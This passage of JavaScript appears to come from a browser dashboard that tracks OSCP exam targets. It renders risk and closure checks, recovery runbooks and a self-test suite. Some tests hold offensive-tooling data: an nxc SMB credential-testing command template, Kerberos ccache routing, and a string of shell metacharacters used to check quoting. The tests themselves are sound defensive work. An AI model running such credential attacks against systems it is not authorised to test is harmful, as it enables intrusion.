 root.innerHTML=`<div class="riskMetric"><b>${r.points}</b>recorded raw point estimate (planning only)</div><div class="riskMetric ${r.total?'':'warn'}"><b>${r.total}</b>target${r.total===1?'':'s'} tracked</div><div class="riskMetric ${r.atRiskTargets.length?'bad':'good'}"><b>${r.atRiskTargets.length}</b>with access but incomplete closure</div><div class="riskMetric ${r.staleTargets.length?'warn':'good'}"><b>${r.staleTargets.length}</b>stale after revert</div><div class="riskMetric ${r.credentialDebt?'warn':'good'}"><b>${r.credentialDebt}</b>untested credential/service pair${r.credentialDebt===1?'':'s'}</div><div class="riskMetric ${r.lastSnapshot?'good':'warn'}"><b>${r.lastSnapshot?'✓':'○'}</b>secret-field-free recovery point<div class="tiny">${esc(snap)}</div></div>`;
 if(open){const next=r.atRiskTargets[0]||r.staleTargets[0]||targets[0];open.disabled=!next;open.textContent=r.atRiskTargets.length?'Open unbanked target →':r.staleTargets.length?'Open stale target →':r.total?'Open current target →':'Add target →'}
}
function openHighestRisk(){
 const r=simpleRiskSummary(),t=r.atRiskTargets[0]||r.staleTargets[0]||activeTarget()||targets[0];if(!t){switchView('workspaceView');return}setActiveTarget(t.id);switchView(r.atRiskTargets.includes(t)?'reportsView':'workspaceView');}
function renderSimplePointProtection(){
 const box=$('#simplePointProtectionStatus');if(!box)return;const t=activeTarget();
 if(!t){box.className='pointStatus';box.innerHTML='<b>No active target.</b><div class="tiny">Add the current exam target, then this gate will show exactly what remains before its points are safe.</div><button class="btn" id="simplePointOpenTarget">Add / select target →</button>';const b=$('#simplePointOpenTarget');if(b)b.onclick=()=>switchView('workspaceView');return}
 const items=closureItems(t),missing=items.filter(x=>!x.ok),done=items.length-missing.length,hasAccess=!!(t.status?.foothold||t.status?.local||t.status?.privesc||t.status?.proof),next=attentionQueue(t)[0];
 box.className=`pointStatus ${hasAccess?(missing.length?'due':'safe'):''}`;
 box.innerHTML=`<div class="row" style="justify-content:space-between;align-items:flex-start"><div><b>${esc(targetLabel(t))}</b> · ${esc(String(t.stage||phaseFor(t)))}</div><b>${done}/${items.length} closure checks</b></div><div class="pointRail">${items.length?items.map(x=>`<span class="${x.ok?'ok':'miss'}">${x.ok?'✓':'○'} ${esc(x.l)}</span>`).join(''):'<span>Closure activates as soon as foothold/local access is recorded.</span>'}</div><div class="tiny"><b>Do now:</b> ${esc(missing.length?'Complete '+missing[0].l:(next?.title||'Write the next action; take a 5–10 minute break if fatigue is rising.'))}</div>`;
}
function renderV16ReliabilityMini(){renderSimplePointProtection();renderSimpleRiskStrip()}
function renderV16Chain(){const t=activeTarget();const s=$('#v15ChainTarget');if(s){s.innerHTML=targets.map(x=>`<option value="${esc(x.id)}">${esc(targetLabel(x))}</option>`).join('')||'<option>No targets</option>';s.value=t?.id||''}if(!t)return;const c=v15Chain(t);for(const k of V16_CHAIN_KEYS){const el=$('#v15Chain'+k[0].toUpperCase()+k.slice(1));if(el)el.value=c[k]||''}$('#v15ChainBanked').checked=!!c.banked;const checks=v15ChainChecks(t);$('#v15ChainStatus').innerHTML=checks.map(x=>`<div class="v15ChainStatus ${x.ok?'ok':'miss'}">${x.ok?'✅':'❌'} ${esc(x.label)}</div>`).join('');$('#v15ChainRepro').innerHTML=v15ReproItems(t).map(x=>`<div class="closureItem ${x.ok?'ok':'miss'}">${x.ok?'✅':'❌'} ${esc(x.l)}</div>`).join('')}
function renderV16(){renderV16Chain();renderSimplePointProtection();renderSimpleRiskStrip();renderCaptureCommand(false)}

const v16PointSetActiveBase=setActiveTarget;setActiveTarget=function(id){v16PointSetActiveBase(id);renderSimplePointProtection();renderSimpleRiskStrip();renderCaptureCommand(false)};
const v16SaveOpsBase=saveOps;saveOps=function(){v16SaveOpsBase();renderSimpleRiskStrip()};
const v16SnapshotNowBase=snapshotNow;snapshotNow=function(reason='manual'){const ok=v16SnapshotNowBase(reason);renderSimpleRiskStrip();return ok};
for(const id of ['capturePlatform','captureKind']){const e=$('#'+id);if(e)e.onchange=()=>renderCaptureCommand(true)}
if($('#capturePath'))$('#capturePath').oninput=()=>renderCaptureCommand(false);
if($('#copyCaptureCommand'))$('#copyCaptureCommand').onclick=async()=>await guardedCopyText($('#captureCommand').textContent,'Proof command',null,{statusEl:$('#copyCaptureCommand')});
if($('#copyCaptureFilename'))$('#copyCaptureFilename').onclick=async()=>{const ok=await copyText($('#captureFilename').textContent);setCopyStatus($('#copyCaptureFilename'),ok,'Screenshot filename copied','Copy blocked');toast(ok?'Screenshot filename copied':'Copy blocked')};
if($('#simpleRiskOpen'))$('#simpleRiskOpen').onclick=openHighestRisk;
if($('#simpleSnapshotNow'))$('#simpleSnapshotNow').onclick=()=>{snapshotNow('simple start');toast('Secret-free recovery point created')};
const v23PreRevertSnapshot=$('#v23PreRevertSnapshot');if(v23PreRevertSnapshot)v23PreRevertSnapshot.onclick=()=>{const t=activeTarget();snapshotNow(`pre-revert ${t?targetLabel(t):'current target'}`);toast('Pre-revert recovery point saved')};

$('#v15ChainTarget').onchange=e=>{setActiveTarget(e.target.value);renderV16Chain();};
$('#v15SeedChain').onclick=()=>{const t=activeTarget();if(!t){toast('No target yet — add a target before seeding an attack path.');return}v15SeedChainFromState(t);renderV16Chain();toast('Attack path seeded from current state — review each step.')};
$('#v15SaveChain').onclick=()=>{const t=activeTarget();if(!t)return;const c=v15Chain(t);for(const k of V16_CHAIN_KEYS){const el=$('#v15Chain'+k[0].toUpperCase()+k.slice(1));c[k]=el.value.trim()}c.banked=$('#v15ChainBanked').checked;saveTargets();renderV16Chain();toast('Causal chain saved')};
$('#v15OpenReport').onclick=()=>{switchView('reportsView');renderReport()};



const V16_RUNBOOKS={
 'VPN / routing':`1. Confirm tun0 exists and has the expected address.\n2. Check ip route and the exam subnet route.\n3. Test one known target by IP.\n4. Separate VPN failure from DNS failure.\n5. If connectivity/target infrastructure is broken, record timestamp + symptoms and contact the proctor/support immediately.\n6. Do not change the attack hypothesis until the network layer is proven.`,
 'Kerberos / AD auth':`1. Resolve the domain/DC correctly.\n2. Compare attacker time with the DC; fix clock skew.\n3. Confirm FQDN / realm / SPN spelling.\n4. Confirm credential format and account scope.\n5. Confirm 88/389/445 reachability.\n6. Re-run one minimal authentication check before changing tools.`,
 'Target changed / revert':`1. Check the Revert Ledger and current target epoch.\n2. Treat shell, tunnel, uploads, service/task edits and temporary sessions as stale.\n3. Re-establish the original foothold from your recorded steps.\n4. Revalidate the exact privilege/configuration prerequisite.\n5. Mark live state revalidated only after proving it.\n6. Banked historical screenshots/proof remain evidence; live-state assumptions do not.`,
 'Tool suddenly broken':`1. Inspect the exact error/output.\n2. Sanitize smart quotes/dashes/hidden characters.\n3. Run local -h/--help and --version.\n4. Verify IP/hostname/user/domain/LHOST and route.\n5. If the hypothesis remains strong, try ONE alternate implementation/manual validation.\n6. If both implementations fail on the same prerequisite, kill/park the hypothesis.`,
 'Console / session failure':`1. Do not clear browser storage.\n2. Test the newest session backup without restoring.\n3. Inspect Autosnapshots and Session Health.\n4. Export any readable current state before recovery.\n5. Restore only after the backup integrity check confirms the schema is usable.\n6. Run State Integrity Doctor and Functional Self-Test after restore.`,
 'Evidence / report failure':`1. Stop attacking once passing points depend on this evidence.\n2. Confirm proof came from original location in an interactive shell.\n3. Confirm target IP is visible in screenshot.\n4. Confirm proof value was submitted before attack end.\n5. Run evidence-file audit against the actual evidence directory.\n6. Run the reproduction gate and Submission Gate; use 7z l to verify archive contents, compare the upload-site MD5 with local md5sum, then click Submit File.`
};
function renderV16Disaster(){const root=$('#v15DisasterButtons');root.innerHTML=Object.keys(V16_RUNBOOKS).map(k=>`<button class="btn v15RunbookBtn" data-runbook="${esc(k)}"><b>${esc(k)}</b><br><span class="tiny">Open deterministic recovery</span></button>`).join('');$$('.v15RunbookBtn').forEach(b=>b.onclick=()=>{$('#v15RunbookTitle').textContent=b.dataset.runbook;$('#v15Runbook').textContent=V16_RUNBOOKS[b.dataset.runbook]})}

/* V19 functional self-tests: pure/deterministic and restore global arrays after each test. */
const V16_SELF_TESTS=[
 ['Storage namespace remains backward-compatible',()=>[STORE==='oscp_v16_',STORE]],
 ['Target upgrade initializes reliability chain',()=>{const t=upgradeV16Target({id:'x',status:{},signals:[],path:[],findings:[],timeline:[]});return[!!t.v15?.chain,'chain='+!!t.v15?.chain]}],
 ['Integrity catches duplicate target IDs',()=>{const x=v15StateIssuesFor({targets:[{id:'a',status:{},path:[],findings:[]},{id:'a',status:{},path:[],findings:[]}],credentials:[],evidenceVault:[],activeTargetId:'a'});return[x.some(i=>i.title==='Duplicate target IDs'),x.map(i=>i.title).join('|')]}],
 ['Integrity catches orphan credential',()=>{const x=v15StateIssuesFor({targets:[{id:'a',status:{},path:[],findings:[]}],credentials:[{user:'u',sourceTarget:'z'}],evidenceVault:[],activeTargetId:'a'});return[x.some(i=>i.title==='Orphan credential source'),x.map(i=>i.title).join('|')]}],
 ['Backup validator accepts current session schema',()=>{const r=v15BackupValidate({app:'OSCP-V19',version:SESSION_SCHEMA_VERSION,targets:[{id:'a'}],credentials:[],activeTargetId:'a'});return[r.ok,JSON.stringify(r)]}],
 ['Timer elements present at boot',()=>{const m=window.__OSCP_TIMER_ELEMENTS_MISSING__||[];return[m.length===0,m.length?'missing: '+m.join(','):'all present']}],
 ['Session payload round-trips wrapper fields',()=>{const p=sessionPayload(false),q=JSON.parse(JSON.stringify(p));const keys=['boardConfig','guardConfig','expertPrefs','freshnessState','preExamState','examClock','revertState','submissionState','adWinningSteps','linuxStrategyState','windowsStrategyState','examRuleLockState'];const missing=keys.filter(k=>!(k in q));return[missing.length===0,missing.length?'missing: '+missing.join(','):'all '+keys.length+' present']}],
 ['Backup validator rejects orphan active target',()=>{const r=v15BackupValidate({version:SESSION_SCHEMA_VERSION,targets:[{id:'a'}],activeTargetId:'z'});return[!r.ok,r.issues.join('|')]}],
 ['Revert stale detector fires',()=>{const t=upgradeV16Target({id:'a',revertEpoch:2,status:{foothold:true},signals:[],path:[],findings:[],timeline:[],v15:{lastRevalidatedEpoch:1,liveStateStale:true}});return[v15StaleItems(t).length>0,v15StaleItems(t).join('|')]}],
 ['Revalidated target clears stale detector',()=>{const t=upgradeV16Target({id:'a',revertEpoch:2,status:{},signals:[],path:[],findings:[],timeline:[],v15:{lastRevalidatedEpoch:2,liveStateStale:false}});return[v15StaleItems(t).length===0,'stale='+v15StaleItems(t).length]}],
 ['Causal chain reports missing links',()=>{const t=upgradeV16Target({id:'a',status:{},signals:[],path:[],findings:[],timeline:[],v15:{chain:{observation:'fact'}}});return[v15ChainChecks(t).filter(x=>!x.ok).length>=5,v15ChainChecks(t).map(x=>`${x.k}:${x.ok}`).join('|')]}],
 ['Evidence closure outranks methodology',()=>{const saved={targets,credentials,evidenceVault,activeTargetId};try{const t=upgradeV16Target({id:'a',ip:'1.2.3.4',role:'linux',status:{foothold:true},signals:['linux-shell'],path:[],findings:[],timeline:[],evidence:{}});targets=[t];credentials=[];evidenceVault=[];activeTargetId='a';const a=v15ScoreActions(t)[0];return[!!a&&a.score>=90,a?`${a.score}:${a.title}`:'none']}finally{targets=saved.targets;credentials=saved.credentials;evidenceVault=saved.evidenceVault;activeTargetId=saved.activeTargetId}}],
 ['Safe repair preview is non-destructive',()=>{const before=JSON.stringify(targets),r=v15SafeRepairPreview();return[JSON.stringify(targets)===before,`preview=${r.length}`]}],
 ['Reproduction gate requires commands',()=>{const t=upgradeV16Target({id:'a',ip:'1.2.3.4',status:{foothold:true},signals:[],path:[],findings:[],timeline:[],report:{title:'x',foothold:'a long enough foothold description',privesc:'',commands:'',screens:'',remediation:''},journal:[],evidence:{}});return[v15ReproItems(t).some(x=>x.l.startsWith('Exact commands')&&!x.ok),v15ReproItems(t).map(x=>`${x.ok?'1':'0'}:${x.l}`).join('|')]}]
 ,['Screenshot filename is target-specific and sanitized',()=>{const x=captureFileName({host:'DC 01 / Lab'},'proof');return[/^DC-01-LAB_proof_\d{8}-\d{4}Z\.png$/.test(x),x]}] /* #909 contract: TARGET_kind_YYYYMMDD-HHMMZ.png (UTC stamp), not the old lowercase original-path name. */
 ,['Cross-target risk detects unbanked access',()=>{const saved={targets,credentials,autosnapshots};try{targets=[upgradeV16Target({id:'risk',ip:'10.10.10.8',status:{foothold:true},signals:[],path:[],findings:[],timeline:[],evidence:{}})];credentials=[];autosnapshots=[];const r=simpleRiskSummary();return[r.atRiskTargets.length===1&&r.lastSnapshot===0,`atRisk=${r.atRiskTargets.length}, snapshot=${r.lastSnapshot}`]}finally{targets=saved.targets;credentials=saved.credentials;autosnapshots=saved.autosnapshots}}]
 ,['Tool arsenal has broad coverage',()=>[TOOL_ARSENAL.length>=65,`tools=${TOOL_ARSENAL.length}`]]
 ,['Tool arsenal IDs are unique',()=>{const n=new Set(TOOL_ARSENAL.map(x=>x.id)).size;return[n===TOOL_ARSENAL.length,`unique=${n}/${TOOL_ARSENAL.length}`]}]
 ,['Tool cards have required decision fields',()=>{const bad=TOOL_ARSENAL.filter(x=>!x.name||!x.category||!x.tier||!x.trigger||!x.command||!x.fallback);return[bad.length===0,bad.map(x=>x.id).join('|')||'complete']}]
 ,['Shell quoting preserves hostile credential characters',()=>{const raw="pa ss$!;'&()";const q=shQuote(raw);return[q.startsWith("'")&&q.endsWith("'")&&q.includes("'\"'\"'"),q]}]
 ,['Token is never routed to password flags',()=>{const out=credCommands({ip:'10.0.0.1'},{id:'x',user:'u',type:'token',secret:'bearer'},'SMB',[`nxc smb 10.0.0.1 -u {U} -p {P}`]).join('\n');return[!out.includes(' -p ')&&out.includes('not generic OS passwords'),out]}]
 ,['SSH key note is never treated as a key path',()=>{const out=credCommands({ip:'10.0.0.1'},{id:'x',user:'u',type:'SSH key',secret:'PRIVATE KEY MATERIAL'},'SSH',[`ssh {U}@10.0.0.1`]).join('\n');return[!out.includes('PRIVATE KEY MATERIAL')&&out.includes('actual key FILE path'),out]}]
 ,['ccache is routed to Kerberos-aware workflow',()=>{const out=credCommands({ip:'10.0.0.1'},{id:'x',user:'u',type:'ccache',secret:'/tmp/u.ccache'},'SMB',[`nxc smb 10.0.0.1 -u {U} -p {P}`]).join('\n');return[!out.includes(' -p ')&&out.includes('KRB5CCNAME'),out]}]
];
function runV16SelfTests(){const backTo=document.querySelector('.view.active')?.id||'simpleExamView';const rows=[];for(let i=0;i<V16_SELF_TESTS.length;i++){const [name,fn]=V16_SELF_TESTS[i];try{const [pass,observed]=fn();rows.push({i:i+1,name,pass:!!pass,observed:String(observed||'')})}catch(e){rows.push({i:i+1,name,pass:false,observed:e.name+': '+e.message})}}const pass=rows.filter(x=>x.pass).length,fail=rows.length-pass;window.__v15SelfTestSummary={total:rows.length,pass,fail,rows};
 /* Browser-smoke find (Dec 2026): the suite's own tests switch views —
    the command-builder routing test lands on commandsView, workbench
    tests on simpleExamView — so running the suite from the Self-Test
    view used to strand the user on simpleExamView (the nav sweep caught
    it: v15SelfTestView never became active). A diagnostic must not move
    the user: restore the entry view without adding history. The summary
    is already assigned above, so the v15 wrapper's once-per-load guard
    does not re-run the suite on the restore. */
 try{if(document.querySelector('.view.active')?.id!==backTo)switchView(backTo,{history:false})}catch(e){}const _sts=$('#v15TestSummary');if(_sts)_sts.innerHTML=`<div><b>${rows.length}</b><br><span class="tiny">tests</span></div><div><b class="v15Pass">${pass}</b><br><span class="tiny">pass</span></div><div><b class="v15Fail">${fail}</b><br><span class="tiny">fail</span></div>`;const _stb=$('#v15TestBody');if(_stb)_stb.innerHTML=rows.map(r=>`<tr><td>${r.i}</td><td><b>${esc(r.name)}</b></td><td>${esc(r.observed).slice(0,500)}</td><td class="${r.pass?'v15Pass':'v15Fail'}">${r.pass?'PASS':'FAIL'}</td></tr>`).join('');return window.__v15SelfTestSummary}

/* Session payload/restore final V19 wrapper. */
const v15SessionBase=sessionPayload;sessionPayload=function(includeSecrets=false){const o=v15SessionBase(includeSecrets);o.app='OSCP-V19';o.version=SESSION_SCHEMA_VERSION;o.ruleSnapshot=V16_RULE_VERIFIED;return o};
const v15RestoreBase=restoreV9Payload;restoreV9Payload=function(o){v15RestoreBase(o);targets=targets.map(upgradeV16Target);saveTargets();renderV16()};

/* Switch/render integration. */
let __initialHeavyDone=false;function scheduleInitialHeavyRenders(){if(__initialHeavyDone)return;__initialHeavyDone=true;const run=()=>setTimeout(()=>{renderAllV14();renderV16Disaster();renderV16();window.OSCP_INITIAL_RENDER_READY=true},120);if(document.readyState==='complete')run();else window.addEventListener('load',run,{once:true})}
const v15SwitchBase=switchView;switchView=function(id){v15SwitchBase(id);if(id==='simpleExamView')renderStartResume();if(id==='v15ChainView')renderV16Chain();if(id==='v15DisasterView')renderV16Disaster();scheduleInitialHeavyRenders()};
window.__OSCP_CORE_STAGE__='complete';